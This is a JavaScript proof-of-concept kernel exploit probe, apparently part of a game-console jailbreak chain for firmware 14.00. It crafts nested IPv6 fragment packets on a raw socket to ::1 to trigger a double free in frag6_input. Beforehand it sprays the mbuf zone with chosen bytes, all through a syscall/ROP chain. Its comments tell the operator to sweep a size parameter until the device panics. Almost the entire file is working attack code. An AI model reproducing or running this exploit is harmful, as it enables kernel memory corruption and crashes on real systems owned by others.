// ⚠ DESTRUCTIVE — NI1 frag6_input double-free trigger, SINGLE geometry per run.
// Reachability of the whole path is CONFIRMED on 14.00 (net_reach.js/net_reach2.js). This probe drives the
// relocating-nested-fragment path so frag6_input (0xffffffff80659ef0) frees the head mbuf and ip6_input
// re-frees it (double free into zone_mbuf). One L1 per run so the outcome is unambiguous:
//   - host.log shows the chain's normal VERDICT + our "NI1 LIVE getpid=..." beacon  => console SURVIVED
//     (no relocation at this L1, or the free was tolerated). Bump NI1_L1 to the next value and re-run.
//   - host.log goes SILENT after the payload GET (no NI1/VERDICT beacons)           => PANIC == the double
//     free fired at this L1. That pins the trigger geometry; console reboots (recoverable).
// Iterate NI1_L1 over 8,16,24,...,80. Spray seeds the per-CPU zone_mbuf cache with {3b,00,00,00} at the
// stale-read offset so the diverged read decodes atomic / nxt=59 (IPPROTO_NONE) -> rip6_input -> m_freem.
// Beacons: NI1. Carrier: raw AF_INET6 proto-0 socket to ::1.

const NI1_L1 = 40;      // <-- the ONLY knob. sweep 8..80 step 8 across runs.
const SYS_SOCKET = 0x61;
const SYS_SENDTO = 0x85;
const SYS_NANOSLEEP = 0xf0;
const SYS_GETPID = 0x14;
const NI1_SOCK_RAW = 3;
const NI1_ICMPV6 = 58;
const NI1_DST = 60;
const NI1_FRAG = 44;
const SPRAY_N = 72;     // sized to the ROP budget (~1984 words); fd forwarding is automatic via socket/fd tags

function ni1_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}
function ni1_put(bytes) {
  const p = malloc(bytes.length);
  for (let i = 0; i < bytes.length; i++) write8(p + i, bytes[i]);
  return p;
}
function ni1_sin6() {
  const s = malloc(28);
  write8(s + 0, 28); write8(s + 1, AF_INET6); write8(s + 23, 1);
  return s;
}
function ni1_fragh(nxt, off8, more, id) {
  const ol = (off8 << 3) | (more ? 1 : 0);
  return [nxt, 0, (ol >> 8) & 0xff, ol & 0xff, (id >>> 24) & 0xff, (id >>> 16) & 0xff, (id >>> 8) & 0xff, id & 0xff];
}
function ni1_padn(n) { const o = [1, n - 2]; for (let i = 0; i < n - 2; i++) o.push(0); return o; }

let ni1 = null;

function poc_run() {
  const backing = native_context.stage.backing;
  const sin6 = ni1_sin6();
  const calls = [];
  let slot = 1;
  const push = (c) => { calls.push(c); return slot++; };

  const raw = ni1_syscall(SYS_SOCKET, [AF_INET6, NI1_SOCK_RAW, 0]);
  raw.socket = true; push(raw);

  // spray: proto-0 packets whose freed mbuf keeps {3b 00 00 00} (nxt=59, offlg=0 => atomic) at its tail.
  const body = [59, 0].concat(ni1_padn(6));
  while (body.length < 96) body.push(0x3b);
  body[92] = 0x3b; body[93] = 0x00; body[94] = 0x00; body[95] = 0x00;
  const sprayBuf = ni1_put(body);
  for (let i = 0; i < SPRAY_N; i++) {
    const s = ni1_syscall(SYS_SENDTO, [0, sprayBuf, body.length, 0, sin6, 28]); s.fd = true; push(s);
  }

  // unfragmentable part = [IPv6][HBH nxt=44]; fragmentable part = [DST2(nxt=44,len L1)][inner FRAG][echo]
  const L1 = NI1_L1;
  const hbh = [NI1_FRAG, 0].concat(ni1_padn(6));                 // 8 bytes, nxt=frag
  const id = 0x4e490000 | (L1 & 0xffff);
  const dst2 = [NI1_FRAG, (L1 >> 3) - 1].concat(ni1_padn(L1 - 2)); // L1 bytes, nxt=frag(inner)
  const innerFrag = ni1_fragh(NI1_ICMPV6, 0, true, 0x7a7a0000 | L1); // the REAL inner frag header (post-pullup)
  const echo = [128, 0, 0, 0, 0x33, 0x33, 0, 1].concat(new Array(24).fill(0x41));

  // outer F1: [IPv6][HBH][outer FRAG nxt=60 off0 M1 id][DST2]   (fragmentable offset 0..L1)
  const f1 = ni1_put(hbh.concat(ni1_fragh(NI1_DST, 0, true, id), dst2));
  // outer F2: [IPv6][HBH][outer FRAG nxt=60 off=L1/8 M0 id][innerFrag][echo]
  const f2 = ni1_put(hbh.concat(ni1_fragh(NI1_DST, L1 >> 3, false, id), innerFrag, echo));

  const s1 = ni1_syscall(SYS_SENDTO, [0, f1, 8 + 8 + dst2.length, 0, sin6, 28]); s1.fd = true;
  const s2 = ni1_syscall(SYS_SENDTO, [0, f2, 8 + 8 + innerFrag.length + echo.length, 0, sin6, 28]); s2.fd = true;
  const sl1 = push(s1); const sl2 = push(s2);
  const ts = malloc(16); write64(ts, 0); write64(ts + 8, 80000000);
  push(ni1_syscall(SYS_NANOSLEEP, [ts, 0]));
  const live = push(ni1_syscall(SYS_GETPID, []));

  // fd forwarding is automatic: raw.socket stores its fd into arg0 of every send tagged .fd
  ni1 = { L1, sl1, sl2, liveSlot: live };
  return calls;
}

function ni1_res(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }

function poc_main() {
  if (!ni1) { beacon('NI1', 'state missing'); flush_beacons(); return; }
  beacon('NI1', `L1=${ni1.L1} f1=${ni1_res(ni1.sl1)} f2=${ni1_res(ni1.sl2)} LIVE getpid=${ni1_res(ni1.liveSlot)} (nonzero => survived; silence after stage => double-free panic at this L1)`);
  flush_beacons();
}
